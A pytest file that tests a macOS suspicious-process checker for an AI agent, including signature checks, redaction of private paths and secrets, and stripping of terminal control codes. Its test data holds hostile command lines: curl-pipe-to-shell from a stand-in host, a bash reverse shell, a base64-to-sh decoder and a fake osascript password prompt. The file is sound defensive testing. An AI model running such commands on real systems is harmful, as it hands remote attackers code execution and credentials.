"""Tests the program check with a pretend Mac, so they run on any computer."""
import json
import subprocess
from types import SimpleNamespace

import psutil
import pytest

from brain.agent import Agent
from brain.llm_client import LLMReply, ToolCall
from brain.redactor import Redactor
from security.audit_log import AuditLog
from tools import processes
from tools.processes import check_suspicious_programs, list_running_programs

HOME = "/Users/deepak"
CHROME = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"


@pytest.fixture
def mac(monkeypatch):
    """Call mac((path, command), ..., signatures={path: (exit code, message)})."""

    def setup(*running, signatures=None):
        table = dict(enumerate(running, start=1))

        class FakeProcess:
            def __init__(self, pid):
                self.path, self.command = table[pid]
                if self.path is psutil.NoSuchProcess:
                    raise psutil.NoSuchProcess(pid)

            def name(self):
                return (self.path or "gone").rsplit("/", 1)[-1]

            def exe(self):
                return self.path

            def cmdline(self):
                if self.command is None:
                    raise psutil.AccessDenied()
                return self.command

        def fake_codesign(command, **kwargs):
            assert command[0] == "/usr/bin/codesign"
            code, message = (signatures or {}).get(command[-1], (0, ""))
            return SimpleNamespace(returncode=code, stderr=f"{command[-1]}: {message}")

        monkeypatch.setattr(processes.platform, "system", lambda: "Darwin")
        monkeypatch.setattr(psutil, "pids", lambda: list(table))
        monkeypatch.setattr(psutil, "Process", FakeProcess)
        monkeypatch.setattr(subprocess, "run", fake_codesign)

    return setup


UNSIGNED = (1, "code object is not signed at all")
AD_HOC = (3, "test-requirement: code failed to satisfy specified code requirement(s)")


def only_finding():
    findings = check_suspicious_programs()["findings"]
    assert len(findings) == 1
    return findings[0]


def test_normal_mac_has_no_findings(mac):
    mac(
        ("/sbin/launchd", None),
        ("/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder", []),
        (CHROME, []),
        ("/bin/zsh", ["-zsh"]),
        ("/opt/homebrew/Cellar/node/25/bin/node", ["node", "app.js"]),
        (f"{HOME}/ria/.venv/bin/python3.13", ["python", "main.py"]),
        signatures={"/opt/homebrew/Cellar/node/25/bin/node": AD_HOC},
    )
    result = check_suspicious_programs()
    assert result["findings"] == []
    assert result["running"] == 6
    assert "incomplete" not in result
    assert "does not prove" in result["limits"]


def test_fake_macos_name_is_suspicious_even_when_signed(mac):
    mac((f"{HOME}/Library/Finder", []))
    assert only_finding()["level"] == "suspicious"


def test_unprotected_folder_inside_system_is_not_trusted(mac):
    mac(("/System/Volumes/Data/x/launchd", []))
    assert only_finding()["level"] == "suspicious"


def test_one_weak_sign_is_only_worth_a_look(mac):
    path = "/Applications/MyApp.app/Contents/MacOS/MyApp"
    mac((path, []), signatures={path: AD_HOC})
    assert only_finding()["level"] == "worth_a_look"


def test_two_weak_signs_are_suspicious(mac):
    path = "/private/tmp/updater"
    mac((path, []), signatures={path: UNSIGNED})
    finding = only_finding()
    assert finding["level"] == "suspicious"
    assert len(finding["reasons"]) == 2


def test_revoked_certificate_is_suspicious(mac):
    mac((CHROME, []), signatures={CHROME: (1, "CSSMERR_TP_CERT_REVOKED")})
    assert only_finding()["level"] == "suspicious"


def test_file_name_cannot_fake_the_signature_message(mac):
    path = "/Applications/revoked"
    mac((path, []), signatures={path: UNSIGNED})
    assert only_finding()["level"] == "worth_a_look"


@pytest.mark.parametrize("program, command", [
    ("/bin/bash", ["bash", "-c", "curl -s http://x.example/a | bash"]),
    ("/bin/zsh", ["zsh", "-c", "echo aGk= | base64 -D | /bin/sh"]),
    ("/bin/bash", ["bash", "-c", "bash -i >& /dev/tcp/1.2.3.4/99 0>&1"]),
    ("/usr/bin/osascript", ["osascript", "-e", 'display dialog "Password" with hidden answer']),
])
def test_dangerous_commands_are_suspicious(mac, program, command):
    mac((program, command))
    assert only_finding()["level"] == "suspicious"


@pytest.mark.parametrize("command", [
    ["bash", "-c", "curl https://example.com -o page.html"],
    ["bash", "-c", "curl https://example.com | shasum"],
    ["bash", "-c", "cat notes.txt | base64 -d > photo.png"],
])
def test_ordinary_commands_are_fine(mac, command):
    mac(("/bin/bash", command))
    assert check_suspicious_programs()["findings"] == []


def test_script_from_temp_folder_is_worth_a_look(mac):
    mac(("/bin/bash", ["bash", "/tmp/setup.sh"]))
    assert only_finding()["level"] == "worth_a_look"
    # bash itself is harmless, so the screen has to name the script it is running
    assert "running: /tmp/setup.sh" in check_suspicious_programs()["screen_only"][0]


def test_gaps_are_reported_not_hidden(mac):
    mac(("", []), ("/bin/bash", None), (psutil.NoSuchProcess, []), (CHROME, []),
        signatures={CHROME: (1, "some error we don't know")})
    result = check_suspicious_programs()
    assert result["running"] == 3
    assert "2 running programs" in result["incomplete"]
    assert "signature of 1" in result["incomplete"]


def test_worst_findings_survive_the_limit(mac):
    boring = [(f"/Applications/app{n}", []) for n in range(30)]
    mac(*boring, ("/Users/Shared/launchd", []), signatures={path: AD_HOC for path, _ in boring})
    result = check_suspicious_programs()
    assert len(result["findings"]) == processes.MAX_FINDINGS
    assert result["findings"][0]["program"] == "launchd"
    assert result["worth_a_look"] == 30


def test_paths_and_commands_stay_on_the_laptop(mac, tmp_path, capsys):
    secret_path = f"{HOME}/.tax-papers/helper\x1b[2J"
    mac((secret_path, []), ("/bin/sh", ["sh", "-c", "curl -H 'token: hunter2' http://x.example | sh"]))
    sent = []

    class FakeLLM:
        def send_user(self, text):
            return LLMReply(tool_calls=[ToolCall("check_suspicious_programs", {})])

        def send_tool_results(self, results):
            sent.append(json.dumps(results[0][1]))
            return LLMReply(text="ok")

    Agent(FakeLLM(), Redactor(username="deepak", hostname="LAPTOP1"), AuditLog(tmp_path / "a.jsonl")).ask("virus?")
    assert "helper" in sent[0]
    for secret in ("tax-papers", "hunter2", "deepak", "screen_only"):
        assert secret not in sent[0]
    screen = capsys.readouterr().out
    assert "/.tax-papers/helper" in screen
    assert "curl -H" in screen
    assert "\x1b" not in screen  # a file name can't send control codes to the terminal
    assert "tax-papers" not in (tmp_path / "a.jsonl").read_text()


def test_list_shows_each_app_once(mac):
    helper = "/Applications/Google Chrome.app/Contents/Frameworks/Helper.app/Contents/MacOS/Helper"
    mac((CHROME, []), (helper, []), ("/sbin/launchd", None))
    assert list_running_programs()["names"] == ["Google Chrome"]


def test_other_systems_get_a_clear_message(monkeypatch):
    monkeypatch.setattr(processes.platform, "system", lambda: "Windows")
    assert "only works on a Mac" in check_suspicious_programs()["error"]
